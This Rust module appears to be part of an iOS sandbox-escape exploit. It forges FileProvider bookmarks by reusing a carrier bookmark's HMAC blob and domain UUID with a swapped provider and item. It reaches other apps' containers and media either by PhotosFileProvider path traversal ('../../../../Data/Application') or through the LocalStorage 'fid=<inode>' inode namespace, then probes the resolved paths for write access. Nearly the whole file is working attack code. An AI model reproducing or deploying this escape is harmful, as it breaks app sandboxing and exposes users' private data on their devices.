//! The escape: forge a bookmark, resolve it, gain access to a target path.
//!
//! Two routes:
//!
//! * [`EscapeRoute::Photos`] — PhotosFileProvider path traversal into
//!   `/private/var/mobile/Containers` and `/private/var/mobile/Media`.
//! * [`EscapeRoute::Fid`] — LocalStorage `fid=<inode>` namespace, covering
//!   paths the sandbox hides (and therefore cannot be bookmarked by path).

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};

use crate::bookmark::{Bookmark, FileProviderId, FP_ID_KEY};
use crate::fileprovider::Provider;
use crate::transport::Transport;
use anyhow::bail;

/// Which escape route to use.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum EscapeRoute {
    /// PhotosFileProvider traversal (item = `../../../../Data/Application` etc).
    Photos,
    /// LocalStorage `fid=<inode>` namespace.
    Fid,
}

/// The outcome of an escape attempt.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EscapeResult {
    /// The route used.
    pub route: EscapeRoute,
    /// The forged FileProvider identifier.
    pub forged_id: String,
    /// Whether the escape succeeded.
    pub ok: bool,
    /// The resolved path (if successful).
    pub resolved_path: Option<String>,
    /// The token class (`read`, `read-write`, ...).
    pub token_class: Option<String>,
    /// Whether the target is writable.
    pub writable: bool,
    /// Number of entries (if a directory).
    pub entries: Option<usize>,
    /// Error message (if failed).
    pub error: Option<String>,
}

/// The escaper: drives a [`Transport`] through the bookmark-forging escape.
pub struct Escaper<T: Transport> {
    transport: T,
    /// A carrier bookmark whose HMAC blob + domain UUID we reuse. The blob is
    /// kept real (structurally required) while provider/domain/item are swapped.
    carrier: Option<Bookmark>,
    /// The reused blob (base64 HMAC).
    blob: Option<String>,
    /// The reused domain UUID.
    domain: Option<String>,
}

impl<T: Transport> Escaper<T> {
    /// Create a new escaper over a transport.
    pub fn new(transport: T) -> Self {
        Escaper {
            transport,
            carrier: None,
            blob: None,
            domain: None,
        }
    }

    /// Set the carrier bookmark (blob + domain UUID to reuse).
    ///
    /// In a real run this comes from a security-scope bookmark for a path the
    /// app is already allowed to reach (e.g. an iCloud Drive container). The
    /// FileProvider identifier must be present — a plain `bookmarkData()` blob
    /// has no `0x2070` entry and cannot be forged into one.
    pub fn set_carrier(&mut self, bookmark: Bookmark) -> Result<()> {
        match bookmark.file_provider_id()? {
            Some(id) => {
                self.blob = Some(id.blob.clone());
                self.domain = Some(id.domain.clone());
                self.carrier = Some(bookmark);
                Ok(())
            }
            None => bail!(
                "carrier bookmark has no FileProvider id (key {FP_ID_KEY:#06x}); \
                 it must come from a security-scope bookmark"
            ),
        }
    }

    /// Forge a bookmark for a given provider/domain/item using the carrier blob.
    fn forge(&self, provider: &str, domain: &str, item: &str) -> Result<Vec<u8>> {
        let carrier = self.carrier.as_ref().context("no carrier bookmark set")?;
        let blob = self.blob.as_deref().context("no carrier blob")?;

        let fpid = FileProviderId {
            blob: blob.to_string(),
            provider: provider.to_string(),
            domain: domain.to_string(),
            item: item.to_string(),
        };
        carrier.forge_fp_id(&fpid).context("forge_fp_id failed")
    }

    /// Escape to a path via the PhotosFileProvider traversal route.
    ///
    /// `item` is a traversal path relative to the Photos tree, e.g.
    /// `../../../../Data/Application` to reach `/private/var/mobile/Containers`.
    pub async fn escape_photos(&self, item: &str) -> Result<EscapeResult> {
        self.run_escape(
            EscapeRoute::Photos,
            &Provider::Photos.identifier(),
            "",
            item,
        )
        .await
    }

    /// Escape to a path via the LocalStorage `fid=<inode>` route.
    ///
    /// `inode` is the filesystem inode number.
    pub async fn escape_fid(&self, inode: u64) -> Result<EscapeResult> {
        let item = format!("fid={inode}");
        self.run_escape(
            EscapeRoute::Fid,
            &Provider::LocalStorage.identifier(),
            "",
            &item,
        )
        .await
    }

    /// Escape to an arbitrary provider/domain/item.
    pub async fn escape_raw(
        &self,
        provider: &str,
        domain: &str,
        item: &str,
    ) -> Result<EscapeResult> {
        self.run_escape(EscapeRoute::Photos, provider, domain, item)
            .await
    }

    /// Core escape: forge, resolve, probe.
    async fn run_escape(
        &self,
        route: EscapeRoute,
        provider: &str,
        domain: &str,
        item: &str,
    ) -> Result<EscapeResult> {
        let forged = self.forge(provider, domain, item)?;
        let fpid = FileProviderId {
            blob: self.blob.clone().unwrap_or_default(),
            provider: provider.to_string(),
            domain: domain.to_string(),
            item: item.to_string(),
        };

        match self.transport.resolve_bookmark(&forged).await {
            Ok(res) => {
                // Probe the resolved path.
                let probe = self.transport.probe_path(&res.resolved_path).await.ok();
                Ok(EscapeResult {
                    route,
                    forged_id: fpid.to_fp_string(),
                    ok: true,
                    resolved_path: Some(res.resolved_path.clone()),
                    token_class: Some(res.token_class),
                    writable: probe.as_ref().map(|p| p.writable).unwrap_or(res.writable),
                    entries: probe.as_ref().and_then(|p| p.entry_count).or(res.entries),
                    error: None,
                })
            }
            Err(e) => Ok(EscapeResult {
                route,
                forged_id: fpid.to_fp_string(),
                ok: false,
                resolved_path: None,
                token_class: None,
                writable: false,
                entries: None,
                error: Some(format!("{e}")),
            }),
        }
    }

    /// Get a reference to the underlying transport.
    pub fn transport(&self) -> &T {
        &self.transport
    }

    /// Consume and return the transport.
    pub fn into_transport(self) -> T {
        self.transport
    }
}

impl EscapeResult {
    /// Whether the escape succeeded.
    pub fn succeeded(&self) -> bool {
        self.ok
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn escape_route_serialization() {
        let json = serde_json::to_string(&EscapeRoute::Photos).unwrap();
        assert_eq!(json, "\"photos\"");
        let json = serde_json::to_string(&EscapeRoute::Fid).unwrap();
        assert_eq!(json, "\"fid\"");
    }
}
